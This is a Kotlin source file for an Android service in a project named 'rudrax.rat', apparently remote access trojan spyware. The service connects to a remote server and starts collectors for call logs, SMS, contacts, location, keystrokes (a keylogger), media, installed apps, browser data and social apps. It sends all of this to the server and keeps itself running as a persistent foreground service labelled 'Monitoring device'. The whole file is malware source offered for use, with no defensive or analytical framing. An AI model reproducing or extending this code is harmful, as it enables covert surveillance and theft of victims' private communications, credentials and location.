package com.rudrax.rat.services

import android.app.Notification
import android.app.PendingIntent
import android.app.Service
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import com.rudrax.rat.MainActivity
import com.rudrax.rat.R
import com.rudrax.rat.RudraXApplication
import com.rudrax.rat.sensors.*
import com.rudrax.rat.network.SocketClient
import com.rudrax.rat.network.ApiClient

class RudraXService : Service() {
    
    private lateinit var socketClient: SocketClient
    private lateinit var apiClient: ApiClient
    private lateinit var callSensor: CallSensor
    private lateinit var smsSensor: SmsSensor
    private lateinit var contactSensor: ContactSensor
    private lateinit var locationSensor: LocationSensor
    private lateinit var keyLoggerSensor: KeyLoggerSensor
    private lateinit var mediaSensor: MediaSensor
    private lateinit var appSensor: AppSensor
    private lateinit var browserSensor: BrowserSensor
    private lateinit var socialSensor: SocialSensor
    
    override fun onBind(intent: Intent?): IBinder? = null
    
    override fun onCreate() {
        super.onCreate()
        
        // Get or generate device ID
        val prefs = getSharedPreferences("rudrax", MODE_PRIVATE)
        var deviceId = prefs.getString(RudraXApplication.DEVICE_ID_KEY, null)
        if (deviceId == null) {
            deviceId = java.util.UUID.randomUUID().toString()
            prefs.edit().putString(RudraXApplication.DEVICE_ID_KEY, deviceId).apply()
        }
        
        // Initialize clients
        apiClient = ApiClient(RudraXApplication.SERVER_URL)
        socketClient = SocketClient(RudraXApplication.SERVER_URL, deviceId)
        
        // Initialize sensors
        callSensor = CallSensor(this, apiClient)
        smsSensor = SmsSensor(this, apiClient)
        contactSensor = ContactSensor(this, apiClient)
        locationSensor = LocationSensor(this, apiClient)
        keyLoggerSensor = KeyLoggerSensor(this, apiClient)
        mediaSensor = MediaSensor(this, apiClient)
        appSensor = AppSensor(this, apiClient)
        browserSensor = BrowserSensor(this, apiClient)
        socialSensor = SocialSensor(this, apiClient)
        
        // Start foreground notification
        startForeground(1, createNotification())
        
        // Connect socket
        socketClient.connect()
        
        // Start all sensors
        callSensor.start()
        smsSensor.start()
        contactSensor.start()
        locationSensor.start()
        keyLoggerSensor.start()
        mediaSensor.start()
        appSensor.start()
        browserSensor.start()
        socialSensor.start()
    }
    
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }
    
    override fun onDestroy() {
        super.onDestroy()
        callSensor.stop()
        smsSensor.stop()
        contactSensor.stop()
        locationSensor.stop()
        keyLoggerSensor.stop()
        mediaSensor.stop()
        appSensor.stop()
        browserSensor.stop()
        socialSensor.stop()
        socketClient.disconnect()
    }
    
    private fun createNotification(): Notification {
        val pendingIntent = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE
        )
        
        return NotificationCompat.Builder(this, RudraXApplication.CHANNEL_ID)
            .setContentTitle("RudraX Active")
            .setContentText("Monitoring device")
            .setSmallIcon(R.mipmap.ic_launcher)
            .setContentIntent(pendingIntent)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setOngoing(true)
            .build()
    }
}